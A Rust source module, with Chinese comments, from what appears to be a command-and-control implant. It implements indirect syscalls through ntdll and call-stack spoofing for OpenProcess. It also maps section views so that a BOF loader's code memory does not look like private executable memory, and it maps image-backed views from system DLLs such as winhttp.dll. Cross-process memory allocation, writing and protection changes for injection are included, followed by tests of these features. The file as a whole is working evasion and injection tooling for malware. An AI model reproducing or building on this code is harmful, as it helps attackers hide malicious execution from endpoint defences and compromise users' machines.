//! 统一原生调用出口。
//!
//! 高信号内存操作优先走 [`crate::syscall`] 的间接 syscall 路径（SSN + ntdll
//! 内 `syscall` 指令），表未初始化或调用失败时回落同语义的 Win32 API，
//! 保证 agent 在 ntdll 布局异常的环境下不会直接崩溃/失联。
//!
//! 本模块只封装「语义与 Win32 等价」的调用：调用方仍按 Win32 约定使用
//! 指针、长度与保护位。间接 syscall 返回 NTSTATUS，成功判定用
//! [`crate::syscall::nt_success`]。

use std::ffi::c_void;

/// 初始化间接 syscall 表。幂等；失败只降级不阻断。
pub fn init() -> bool {
    #[cfg(all(windows, target_arch = "x86_64"))]
    {
        match crate::syscall::init() {
            Ok(()) => true,
            Err(error) => {
                tracing::warn!(%error, "间接 syscall 表初始化失败，回落 Win32 API");
                false
            }
        }
    }
    #[cfg(not(all(windows, target_arch = "x86_64")))]
    {
        false
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
#[allow(unsafe_code, clippy::not_unsafe_ptr_arg_deref)]
mod imp {
    use super::*;

    use windows_sys::Win32::Foundation::{CloseHandle, GENERIC_READ, HANDLE, INVALID_HANDLE_VALUE};
    use windows_sys::Win32::Storage::FileSystem::{CreateFileW, FILE_SHARE_READ, OPEN_EXISTING};
    use windows_sys::Win32::System::Memory::{
        MEM_COMMIT, MEM_RELEASE, MEM_RESERVE, PAGE_READONLY, PAGE_READWRITE,
    };

    /// 当前进程伪句柄。
    const CURRENT_PROCESS: isize = -1;

    /// `SECTION_ALL_ACCESS`（STANDARD_RIGHTS_REQUIRED | 所有 SECTION_* 访问位）。
    const SECTION_ALL_ACCESS: usize = 0x000F_001F;
    /// 分页文件后备的已提交段（无文件句柄）。
    const SEC_COMMIT: usize = 0x0800_0000;
    /// `ViewUnmap`：视图在 `NtUnmapViewOfSection` 时解除。
    const VIEW_UNMAP: usize = 2;
    /// `ViewShare`：映像段映射时共享节对象。
    const VIEW_SHARE: usize = 1;
    /// `SEC_IMAGE`：按 PE 映像语义映射文件。
    const SEC_IMAGE: usize = 0x0100_0000;

    /// 分页文件后备的段映射视图（`MEM_MAPPED`）。
    ///
    /// BOF 装载器用它在同一块内存里放节映像与近地址 arena。与 `VirtualAlloc`
    /// 的 `MEM_PRIVATE` 相比，`VirtualQuery` 看到的类型是 `MEM_MAPPED`，不会
    /// 呈现为 “private RX”。字段由 `Drop` 负责解除映射并关闭段句柄。
    pub struct SectionView {
        /// 映射视图基址。
        base: *mut c_void,
        /// `NtCreateSection` 返回的段句柄。
        section: isize,
        /// 内核实际映射的视图长度，单位字节。
        len: usize,
    }

    impl SectionView {
        /// 申请并映射 `size` 字节、返回时为 `PAGE_READWRITE` 的段视图；
        /// `hint` 为 0 时由内核选址。
        ///
        /// Windows 把“映射时的保护位”当作该视图后续可切换的上限，因此内部先以
        /// RWX 映射（此刻视图是刚创建的空白页），立刻整体降为 RW；调用方之后
        /// 仍可按节把它降到 RX/RO。返回后不存在可写可执行页。
        pub fn alloc(size: usize, hint: *const c_void) -> Option<Self> {
            if size == 0 {
                return None;
            }
            let mut section: usize = 0;
            let mut maximum_size = size as u64;
            // 段页保护与视图初始保护都取 RWX，作为后续按节切换 RX/RO 的上限；
            // 映射完成后立即整体降为 RW（见下），所以 alloc 返回后在途页不含 RWX。
            // SAFETY: uwd 的 syscall! 宏内部已是 unsafe；参数均为本函数持有的局部变量。
            let created = uwd::syscall!(
                "NtCreateSection",
                uwd::AsPointer::as_ptr_mut(&mut section),
                SECTION_ALL_ACCESS,
                0usize, // ObjectAttributes
                uwd::AsPointer::as_ptr_mut(&mut maximum_size),
                windows_sys::Win32::System::Memory::PAGE_EXECUTE_READWRITE as usize,
                SEC_COMMIT,
                0usize // FileHandle = NULL：分页文件后备
            );
            let created_status = match created {
                Ok(value) => value as i32,
                Err(_) => -1,
            };
            if created_status < 0 || section == 0 {
                return None;
            }

            let mut base = hint as usize;
            let mut view_size = size;
            // SAFETY: 同上；section 是刚创建成功的有效句柄。
            let mapped = uwd::syscall!(
                "NtMapViewOfSection",
                section,
                CURRENT_PROCESS as usize,
                uwd::AsPointer::as_ptr_mut(&mut base),
                0usize, // ZeroBits
                0usize, // CommitSize
                0usize, // SectionOffset
                uwd::AsPointer::as_ptr_mut(&mut view_size),
                VIEW_UNMAP,
                0usize, // AllocationType
                windows_sys::Win32::System::Memory::PAGE_EXECUTE_READWRITE as usize
            );
            let mapped_status = match mapped {
                Ok(value) => value as i32,
                Err(_) => -1,
            };
            if mapped_status < 0 || base == 0 {
                // SAFETY: 段句柄有效且尚未映射视图，直接关闭避免泄漏。
                let _ = uwd::syscall!("NtClose", section);
                return None;
            }
            // 视图的可执行上限由映射时的保护位决定：先以 RWX 映射（此时视图为空），
            // 随即整体降为 RW；装载器写完数据、执行前再按节切到 RX。
            let mut demote_base = base;
            let mut demote_size = view_size;
            let mut old_protect = 0u32;
            let demoted = uwd::syscall!(
                "NtProtectVirtualMemory",
                CURRENT_PROCESS as usize,
                uwd::AsPointer::as_ptr_mut(&mut demote_base),
                uwd::AsPointer::as_ptr_mut(&mut demote_size),
                PAGE_READWRITE as usize,
                uwd::AsPointer::as_ptr_mut(&mut old_protect)
            );
            if demoted.map(|value| value as i32).unwrap_or(-1) < 0 {
                let _ = uwd::syscall!("NtUnmapViewOfSection", CURRENT_PROCESS, base);
                let _ = uwd::syscall!("NtClose", section);
                return None;
            }
            Some(Self { base: base as *mut c_void, section: section as isize, len: view_size })
        }

        /// 映射视图基址。
        pub fn base(&self) -> *mut c_void {
            self.base
        }

        /// 内核实际映射的视图长度，单位字节。
        pub fn view_len(&self) -> usize {
            self.len
        }
    }

    impl Drop for SectionView {
        fn drop(&mut self) {
            // SAFETY: base/section 来自成功的 map/create，Drop 只会执行一次。
            let _ = uwd::syscall!("NtUnmapViewOfSection", CURRENT_PROCESS, self.base as usize);
            let _ = uwd::syscall!("NtClose", self.section as usize);
        }
    }

    /// 从系统 DLL 文件映射的 image-backed 视图（`MEM_IMAGE`）。
    ///
    /// 仅用于 F5 实验路径；段句柄在映射后即可关闭，Drop 只解除视图。
    pub struct ImageSectionView {
        /// 映射视图基址。
        base: *mut c_void,
        /// 映像大小，单位字节。
        len: usize,
    }

    impl ImageSectionView {
        /// 尝试从系统 DLL 建立至少 `minimum_size` 字节的 image-backed 视图。
        pub fn alloc(minimum_size: usize) -> Option<Self> {
            if minimum_size == 0 {
                return None;
            }
            const CANDIDATES: [&str; 4] = [
                r"C:\Windows\System32\winhttp.dll",
                r"C:\Windows\System32\winmm.dll",
                r"C:\Windows\System32\wldap32.dll",
                r"C:\Windows\System32\netapi32.dll",
            ];
            for path in CANDIDATES {
                if let Some(view) = Self::map_path(path, minimum_size) {
                    return Some(view);
                }
            }
            None
        }

        fn map_path(path: &str, minimum_size: usize) -> Option<Self> {
            use std::os::windows::ffi::OsStrExt;

            let wide: Vec<u16> =
                std::ffi::OsStr::new(path).encode_wide().chain(std::iter::once(0)).collect();
            // SAFETY: wide 是以 NUL 结尾的只读路径；其余参数按 Win32 约定传空/0。
            let file = unsafe {
                CreateFileW(
                    wide.as_ptr(),
                    GENERIC_READ,
                    FILE_SHARE_READ,
                    std::ptr::null(),
                    OPEN_EXISTING,
                    0,
                    std::ptr::null_mut(),
                )
            };
            if file == INVALID_HANDLE_VALUE {
                return None;
            }

            let mut section: usize = 0;
            // SAFETY: uwd 宏内部已封装 unsafe；section 是成功的句柄。
            let created = uwd::syscall!(
                "NtCreateSection",
                uwd::AsPointer::as_ptr_mut(&mut section),
                SECTION_ALL_ACCESS,
                0usize,
                0usize,
                PAGE_READONLY as usize,
                SEC_IMAGE,
                file as usize
            );
            // SAFETY: file 来自成功的 CreateFileW，所有权只在这里关闭一次。
            unsafe {
                CloseHandle(file);
            }
            if created.map(|value| value as i32).unwrap_or(-1) < 0 || section == 0 {
                return None;
            }

            let mut base: usize = 0;
            let mut view_size: usize = 0;
            // SAFETY: section 有效；ViewSize 由内核写回。
            let mapped = uwd::syscall!(
                "NtMapViewOfSection",
                section,
                CURRENT_PROCESS as usize,
                uwd::AsPointer::as_ptr_mut(&mut base),
                0usize,
                0usize,
                0usize,
                uwd::AsPointer::as_ptr_mut(&mut view_size),
                VIEW_SHARE,
                0usize,
                PAGE_READWRITE as usize
            );
            // 视图已建立后即可关闭段句柄，视图本身保持有效。
            let _ = uwd::syscall!("NtClose", section);
            if mapped.map(|value| value as i32).unwrap_or(-1) < 0
                || base == 0
                || view_size < minimum_size
            {
                if base != 0 {
                    let _ = uwd::syscall!("NtUnmapViewOfSection", CURRENT_PROCESS as usize, base);
                }
                return None;
            }
            Some(Self { base: base as *mut c_void, len: view_size })
        }

        /// 映像视图基址。
        pub fn base(&self) -> *mut c_void {
            self.base
        }

        /// 映像大小，单位字节。
        pub fn view_len(&self) -> usize {
            self.len
        }
    }

    impl Drop for ImageSectionView {
        fn drop(&mut self) {
            // SAFETY: base 来自成功的 NtMapViewOfSection，Drop 只执行一次。
            let _ =
                uwd::syscall!("NtUnmapViewOfSection", CURRENT_PROCESS as usize, self.base as usize);
        }
    }

    /// 申请 RW 内存；优先间接 syscall，失败回落 `VirtualAlloc(NULL, ..)`。
    pub fn virtual_alloc(size: usize, protect: u32) -> *mut c_void {
        let mut base: *mut c_void = std::ptr::null_mut();
        let mut region = size;
        let status = crate::syscall::nt_allocate_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            0,
            &mut region,
            MEM_COMMIT | MEM_RESERVE,
            protect,
        );
        if crate::syscall::nt_success(status) && !base.is_null() {
            return base;
        }
        // SAFETY: 参数与 Win32 契约一致；失败返回空指针由调用方处理。
        unsafe {
            crate::dynapi::virtual_alloc(std::ptr::null(), size, MEM_COMMIT | MEM_RESERVE, protect)
        }
    }

    /// 在 `hint` 附近申请内存；优先间接 syscall，失败回落 `VirtualAlloc(hint, ..)`。
    pub fn virtual_alloc_hint(hint: *const c_void, size: usize, protect: u32) -> *mut c_void {
        let mut base = hint as *mut c_void;
        let mut region = size;
        let status = crate::syscall::nt_allocate_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            0,
            &mut region,
            MEM_COMMIT | MEM_RESERVE,
            protect,
        );
        if crate::syscall::nt_success(status) && !base.is_null() {
            return base;
        }
        // SAFETY: hint 只是偏好地址，内核可忽略。
        unsafe { crate::dynapi::virtual_alloc(hint, size, MEM_COMMIT | MEM_RESERVE, protect) }
    }

    /// 释放虚拟内存；优先间接 syscall，失败回落 `VirtualFree(.., MEM_RELEASE)`。
    pub fn virtual_free(addr: *mut c_void) {
        if addr.is_null() {
            return;
        }
        let mut base = addr;
        let mut size: usize = 0;
        let status = crate::syscall::nt_free_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            &mut size,
            MEM_RELEASE,
        );
        if crate::syscall::nt_success(status) {
            return;
        }
        // SAFETY: 调用方只释放自己申请过的基址。
        unsafe {
            crate::dynapi::virtual_free(addr, 0, MEM_RELEASE);
        }
    }

    /// 修改本进程内存保护；成功返回原保护位。优先间接 syscall。
    pub fn virtual_protect(addr: *mut c_void, size: usize, new_protect: u32) -> Option<u32> {
        let mut base = addr;
        let mut region = size;
        let mut old: u32 = 0;
        let status = crate::syscall::nt_protect_virtual_memory(
            CURRENT_PROCESS,
            &mut base,
            &mut region,
            new_protect,
            &mut old,
        );
        if crate::syscall::nt_success(status) {
            return Some(old);
        }
        let mut fallback_old: u32 = 0;
        // SAFETY: 参数由调用方按 Win32 契约给出。
        let ok =
            unsafe { crate::dynapi::virtual_protect(addr, size, new_protect, &mut fallback_old) };
        if ok != 0 { Some(fallback_old) } else { None }
    }

    /// 在目标进程申请 RW 内存；优先间接 syscall，失败回落 `VirtualAllocEx`。
    pub fn virtual_alloc_ex(process: isize, size: usize, protect: u32) -> *mut c_void {
        let mut base: *mut c_void = std::ptr::null_mut();
        let mut region = size;
        let status = crate::syscall::nt_allocate_virtual_memory(
            process,
            &mut base,
            0,
            &mut region,
            MEM_COMMIT | MEM_RESERVE,
            protect,
        );
        if crate::syscall::nt_success(status) && !base.is_null() {
            return base;
        }
        // SAFETY: process 是调用方持有的有效进程句柄。
        unsafe {
            crate::dynapi::virtual_alloc_ex(
                process as HANDLE,
                std::ptr::null(),
                size,
                MEM_COMMIT | MEM_RESERVE,
                protect,
            )
        }
    }

    /// 写入目标进程内存；优先间接 syscall，失败回落 `WriteProcessMemory`。
    pub fn write_process_memory(
        process: isize,
        base: *mut c_void,
        buffer: *const c_void,
        size: usize,
    ) -> bool {
        let mut written: usize = 0;
        let status =
            crate::syscall::nt_write_virtual_memory(process, base, buffer, size, &mut written);
        if crate::syscall::nt_success(status) && written == size {
            return true;
        }
        let mut fallback_written: usize = 0;
        // SAFETY: 参数由调用方按 Win32 契约给出。
        let ok = unsafe {
            crate::dynapi::write_process_memory(
                process as HANDLE,
                base,
                buffer,
                size,
                &mut fallback_written,
            )
        };
        ok != 0
    }

    /// 修改目标进程内存保护；优先间接 syscall，失败回落 `VirtualProtectEx`。
    pub fn virtual_protect_ex(
        process: isize,
        addr: *mut c_void,
        size: usize,
        new_protect: u32,
    ) -> bool {
        let mut base = addr;
        let mut region = size;
        let mut old: u32 = 0;
        let status = crate::syscall::nt_protect_virtual_memory(
            process,
            &mut base,
            &mut region,
            new_protect,
            &mut old,
        );
        if crate::syscall::nt_success(status) {
            return true;
        }
        let mut fallback_old: u32 = 0;
        let ok = unsafe {
            crate::dynapi::virtual_protect_ex(
                process as HANDLE,
                addr as *const c_void,
                size,
                new_protect,
                &mut fallback_old,
            )
        };
        ok != 0
    }

    /// `PAGE_READWRITE` 常量转发给非 Windows 调用方时保持一致语义。
    pub const PROTECT_READWRITE: u32 = PAGE_READWRITE;

    /// `OpenProcess`（uwd 合成栈）：返回真实句柄，失败时回落直接调用。
    pub fn open_process(pid: u32, access: u32) -> HANDLE {
        const OPEN_PROCESS: u64 = crate::strhash::fnv1a64(b"OpenProcess");
        if let Some(target) = crate::dynapi::export(crate::dynapi::Module::Kernel32, OPEN_PROCESS) {
            // SAFETY: target 是 OpenProcess 的 Win32 函数指针；uwd 的合成栈
            // 负责构造合法调用帧并按 Win64 ABI 传参，参数与 Win32 契约一致。
            let handle = uwd::spoof!(target as *mut c_void, access as usize, 0usize, pid as usize);
            if let Ok(handle) = handle
                && !handle.is_null()
            {
                return handle as HANDLE;
            }
        }
        // SAFETY: 与 OpenProcess 的 Win32 契约一致。
        unsafe { crate::dynapi::open_process(access, 0, pid) }
    }
}

#[cfg(all(windows, target_arch = "x86_64"))]
pub use imp::{
    ImageSectionView, PROTECT_READWRITE, SectionView, open_process, virtual_alloc,
    virtual_alloc_ex, virtual_alloc_hint, virtual_free, virtual_protect, virtual_protect_ex,
    write_process_memory,
};

#[cfg(not(all(windows, target_arch = "x86_64")))]
mod stub {
    use super::*;

    /// 非 Windows 构建：返回空指针，调用方按分配失败处理。
    pub fn virtual_alloc(_size: usize, _protect: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
    pub fn virtual_alloc_hint(_hint: *const c_void, _size: usize, _protect: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
    pub fn virtual_free(_addr: *mut c_void) {}
    pub fn virtual_protect(_addr: *mut c_void, _size: usize, _new_protect: u32) -> Option<u32> {
        None
    }
    pub fn virtual_alloc_ex(_process: isize, _size: usize, _protect: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
    pub fn write_process_memory(
        _process: isize,
        _base: *mut c_void,
        _buffer: *const c_void,
        _size: usize,
    ) -> bool {
        false
    }
    pub fn virtual_protect_ex(
        _process: isize,
        _addr: *mut c_void,
        _size: usize,
        _new_protect: u32,
    ) -> bool {
        false
    }
    pub const PROTECT_READWRITE: u32 = 0x04;
    pub fn open_process(_pid: u32, _access: u32) -> *mut c_void {
        std::ptr::null_mut()
    }
}

#[cfg(not(all(windows, target_arch = "x86_64")))]
pub use stub::{
    PROTECT_READWRITE, open_process, virtual_alloc, virtual_alloc_ex, virtual_alloc_hint,
    virtual_free, virtual_protect, virtual_protect_ex, write_process_memory,
};

#[cfg(all(test, windows, target_arch = "x86_64"))]
mod tests {
    #![allow(unsafe_code)]

    use super::*;

    /// 初始化 syscall 表后，alloc → protect → free 必须全程走通。
    #[test]
    fn indirect_syscall_alloc_protect_free_roundtrip() {
        assert!(init(), "syscall table init must succeed on Windows");
        let ptr = virtual_alloc(4096, 0x04 /* PAGE_READWRITE */);
        assert!(!ptr.is_null(), "virtual_alloc failed");
        let old = virtual_protect(ptr, 4096, 0x20 /* PAGE_EXECUTE_READ */);
        assert!(old.is_some(), "virtual_protect failed");
        virtual_free(ptr);
    }

    /// 带合成栈的 `OpenProcess` 必须返回可用的当前进程句柄。
    #[test]
    fn spoofed_open_process_current_pid_returns_handle() {
        let pid = std::process::id();
        let handle = open_process(pid, 0x1000 /* PROCESS_QUERY_LIMITED_INFORMATION */);
        assert!(!handle.is_null(), "合成栈 OpenProcess 返回空句柄");
        // SAFETY: handle 由 OpenProcess 返回且归本进程所有。
        unsafe { windows_sys::Win32::Foundation::CloseHandle(handle) };
    }

    /// 段映射视图必须是 MEM_MAPPED、可写可改保护，并在 Drop 后解除映射。
    #[test]
    fn section_view_is_mapped_and_released() {
        use windows_sys::Win32::System::Memory::{
            MEM_FREE, MEM_MAPPED, MEMORY_BASIC_INFORMATION, VirtualProtect, VirtualQuery,
        };

        let view =
            SectionView::alloc(8192, std::ptr::null()).expect("pagefile-backed section view alloc");
        let base = view.base();
        assert!(!base.is_null());
        assert!(view.view_len() >= 8192);
        // SAFETY: 视图按 RW 映射，8192 字节均在视图内。
        unsafe { std::ptr::write_bytes(base as *mut u8, 0x5A, 8192) };
        // SAFETY: baseline 指针有效。
        assert_eq!(unsafe { *(base as *const u8) }, 0x5A);

        let mut info: MEMORY_BASIC_INFORMATION = unsafe { std::mem::zeroed() };
        // SAFETY: info 是合法的输出缓冲。
        let queried = unsafe {
            VirtualQuery(base, &mut info, std::mem::size_of::<MEMORY_BASIC_INFORMATION>())
        };
        assert_eq!(queried, std::mem::size_of::<MEMORY_BASIC_INFORMATION>());
        assert_eq!(info.Type, MEM_MAPPED, "BOF section view must be MEM_MAPPED");

        let mut old = 0u32;
        // SAFETY: 修改该视图第一页为 RX，验证映射视图支持保护位切换。
        let ok = unsafe {
            VirtualProtect(base, 4096, 0x20 /* PAGE_EXECUTE_READ */, &mut old)
        };
        let last_error = std::io::Error::last_os_error();
        assert_ne!(ok, 0, "VirtualProtect on section view failed: {last_error}");

        // SAFETY: 释放视图后原地址应回到 MEM_FREE。
        drop(view);
        let mut after: MEMORY_BASIC_INFORMATION = unsafe { std::mem::zeroed() };
        let queried = unsafe {
            VirtualQuery(base, &mut after, std::mem::size_of::<MEMORY_BASIC_INFORMATION>())
        };
        assert_ne!(queried, 0);
        assert_eq!(after.State, MEM_FREE, "section view must be unmapped on Drop");
    }
}
